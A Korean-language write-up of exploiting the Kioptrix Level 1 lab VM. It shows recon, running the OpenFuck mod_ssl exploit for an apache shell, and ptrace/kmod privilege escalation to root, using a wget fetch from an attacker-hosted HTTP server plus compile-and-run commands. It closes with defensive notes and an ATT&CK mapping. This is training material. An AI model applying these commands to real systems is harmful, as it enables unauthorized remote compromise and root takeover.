# Kioptrix Level 1

Apache `mod_ssl 2.8.4`의 OpenFuck(CVE-2002-0082) 버퍼 오버플로우로 `apache` 쉘을 얻고, 커널 2.4.x의 ptrace/kmod(CVE-2003-0127) 로컬 익스플로잇으로 root를 획득한 과정이다. 두 익스플로잇 모두 공개 PoC를 **그대로는 쓸 수 없어** 최신 공격 환경과 32비트 타깃에 맞게 고쳐야 했고, 이 "적응" 과정이 이 머신의 핵심이다.

> 로컬 호스트 전용(Host-only) 네트워크의 격리된 랩에서 실습했다.

---

## 1. 정찰 — 포트/서비스 스캔

```bash
sudo nmap -sn 192.168.x.0/24        # 호스트 탐색
sudo nmap -sV 192.168.x.134         # 서비스 버전 스캔
```

![nmap 호스트 탐색 + 포트/서비스 스캔](images/kioptrix-level-1/01_nmap-scan.png)

| 포트 | 서비스 | 버전 |
|---|---|---|
| 22 | SSH | OpenSSH 2.9p2 (protocol 1.99) |
| 80 | HTTP | Apache 1.3.20 (Unix, Red-Hat) **mod_ssl/2.8.4 OpenSSL/0.9.6b** |
| 111 | rpcbind | RPC |
| 139 | netbios-ssn | Samba smbd (workgroup MYGROUP) |
| 443 | ssl/https | Apache 1.3.20 **mod_ssl/2.8.4 OpenSSL/0.9.6b** |
| 1024 | status | rpc.statd |

결정적 단서는 **443의 `mod_ssl/2.8.4` + `OpenSSL/0.9.6b`** — OpenFuck(CVE-2002-0082)의 대상 버전이다.

### 보조 열거 (웹 · SMB)

- **웹(80)**: `/manual` 등에서 디렉터리 리스팅이 열려 Apache 기본 문서가 노출됐다(버전 핑거프린팅 보조).
- **SMB(139)**: `smbclient -L //192.168.x.134/ -N` 로 **익명(null) 세션**이 성공했다. 공유는 `IPC$`/`ADMIN$`뿐이라 실제 파일 접근은 없었지만, `enum4linux`의 RID 사이클링으로 계정·그룹이 열거됐다.
  - `os version : 4.5`는 Samba가 NT를 흉내 낼 때 쓰는 호환 문자열이라 **실제 Samba 버전이 아니다**(해석 주의).

---

## 2. 초기 침투 — OpenFuck (mod_ssl RCE)

```bash
searchsploit openssl 0.9.6b
searchsploit mod_ssl 2.8.4
```

![searchsploit 결과](images/kioptrix-level-1/02_searchsploit.png)

`Apache mod_ssl < 2.8.7 OpenSSL - 'OpenFuckV2.c' Remote Buffer Overflow`를 선택했다(원조 `764.c`는 최신 환경에서 컴파일이 까다로워 패치판 `47080.c`를 사용).

### 컴파일 — 의존성 트러블슈팅

```bash
searchsploit -m 47080
gcc -o OpenFuck 47080.c -lcrypto
```

- **`openssl/ssl.h: No such file or directory`** → OpenSSL 개발 헤더가 없어서다. `sudo apt install libssl-dev`로 해결.
- **`RC4/MD5/RSA ... is deprecated` 경고 다수** → OpenSSL 3.x에서 deprecated된 함수들이지만 **경고일 뿐 컴파일은 성공**. `error:`가 없음을 확인하고 진행.

![OpenFuck 컴파일 완료 + 타깃 목록](images/kioptrix-level-1/03_openfuck-compile-usage.png)

### 타깃 오프셋 선택 → 실행

인자 없이 실행하면 OS/Apache별 오프셋 목록이 나온다. 타깃이 RedHat 7.2 + apache-1.3.20이므로 `0x6b`를 선택했다.

![타깃 오프셋 0x6b 선택](images/kioptrix-level-1/04_target-offset.png)

```bash
./OpenFuck 0x6b 192.168.x.134 443 -c 40
```

SSL 연결 후 쉘이 떨어졌다.

```
uid=48(apache) gid=48(apache) groups=48(apache)
```

OpenFuck은 쉘 직후 자동으로 `ptrace-kmod.c`를 타깃에서 `wget`해 root로 올리려 하지만, Host-only 네트워크라 타깃에 인터넷이 없어(`Host not found`) 2단계는 실패했다. 여기서 **수동 권한 상승**으로 전환한다.

---

## 3. 권한 상승 — ptrace/kmod (아키텍처 트러블슈팅)

RedHat 7.2는 커널 2.4.x라 **ptrace/kmod 로컬 루트(CVE-2003-0127)**가 적용된다. 타깃엔 인터넷이 없지만 같은 대역의 공격자 VM은 접근 가능하니, 공격자 쪽에서 파일을 호스팅해 전송했다.

**이번 머신 최대 교훈 — 아키텍처 불일치:** 처음 받은 `ptrace-kmod.c`가 컴파일에 실패했다.

```
ptrace-kmod.c:171: `ORIG_RAX' undeclared
```

`ORIG_RAX`는 **64비트** 레지스터다. 타깃은 **32비트(i386)**라 `ORIG_EAX`를 쓰는 원본이 필요한데, 받은 파일은 누군가 64비트로 포팅한 버전이었다.

```bash
searchsploit -m 3          # EDB-3: 공식 32비트 RedHat ptrace/kmod (CVE-2003-0127)
grep ORIG_ 3.c             # 출력 없음 = 64비트 매크로 없음 = 32비트 원본 확인
```

공격자 VM에서 호스팅하고, 타깃 쉘에서 받아 컴파일·실행했다(`-O`로 파일명을 강제해 옛 파일 덮어쓰기를 방지).

```bash
# 공격자 VM
python3 -m http.server 8000

# 타깃(apache) 쉘
cd /tmp && rm -f ptrace-kmod.c exploit
wget -O ptrace-kmod.c http://192.168.x.132:8000/ptrace-kmod.c
gcc -o exploit ptrace-kmod.c && ./exploit
id
```

32비트 원본은 타깃의 gcc 2.96이 깔끔하게 컴파일했고, root를 획득했다.

![OpenFuck → apache 쉘 → ptrace/kmod → root](images/kioptrix-level-1/05_root-shell.png)

```
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),...
```

---

## 핵심 학습 — 공개 PoC "살려 쓰기"

구형 PoC는 그대로 돌지 않는다. 환경에 맞게 적응시키는 것 자체가 역량이다.

| 막힘 | 원인 | 해결 |
|---|---|---|
| `openssl/ssl.h 없음` | OpenSSL 개발 헤더 미설치 | `apt install libssl-dev` |
| `RC4/MD5 deprecated` | OpenSSL 3.x에서 deprecated | 경고일 뿐, 컴파일 성공 |
| `ORIG_RAX undeclared` | 64비트 소스 ↔ 32비트 타깃 | `grep ORIG_`로 EAX(32)/RAX(64) 구분, 올바른 원본 사용 |
| ptrace-kmod 자동 다운로드 실패 | Host-only = 타깃 인터넷 없음 | 공격자 VM의 `http.server`로 호스팅 후 전송 |

공개 PoC는 **아키텍처·의존성·네트워크 전제**를 반드시 확인하고 써야 한다. 같은 `ptrace-kmod.c`라도 64비트 포팅본은 32비트 타깃에서 컴파일되지 않는다.

---

## 방어 관점

- **EOL 스택 운영**: Apache 1.3.20 / mod_ssl 2.8.4 / OpenSSL 0.9.6b / OpenSSH 2.9 — 지원 종료 버전을 운영계에 두지 않는다. mod_ssl은 2.8.7, OpenSSL은 상위 버전에서 KEY_ARG 오버플로우가 수정됐다.
- **커널 패치**: ptrace/kmod는 커널 2.4 후반에서 수정됐다.
- **불필요 서비스·정보 노출 최소화**: SMB null 세션 허용, rpcbind/statd 노출은 그 자체로 점검 지적 항목이다. CTF는 "뚫리는가"를 보지만 점검은 "불필요하게 노출됐는가"를 본다 — 평가 기준이 다르다.

---

## MITRE ATT&CK 매핑

| 수행 내용 | Tactic | Technique | ID |
|---|---|---|---|
| nmap 포트/서비스 스캔 | Discovery | Network Service Discovery | T1046 |
| smbclient 익명(null) 세션 | Discovery | Network Share Discovery | T1135 |
| enum4linux RID 사이클링 계정 열거 | Discovery | Account Discovery | T1087 |
| searchsploit으로 익스플로잇 확보 | Resource Development | Obtain Capabilities: Exploits | T1588.005 |
| OpenFuck(mod_ssl) 원격 코드 실행 | Initial Access | Exploit Public-Facing Application | T1190 |
| ptrace/kmod 로컬 루트 | Privilege Escalation | Exploitation for Privilege Escalation | T1068 |

---

## 사용 도구

`nmap` · `gobuster` · `smbclient` · `enum4linux` · `searchsploit` · `gcc` · `python http.server` · OpenFuckV2(47080.c) · ptrace-kmod(CVE-2003-0127)
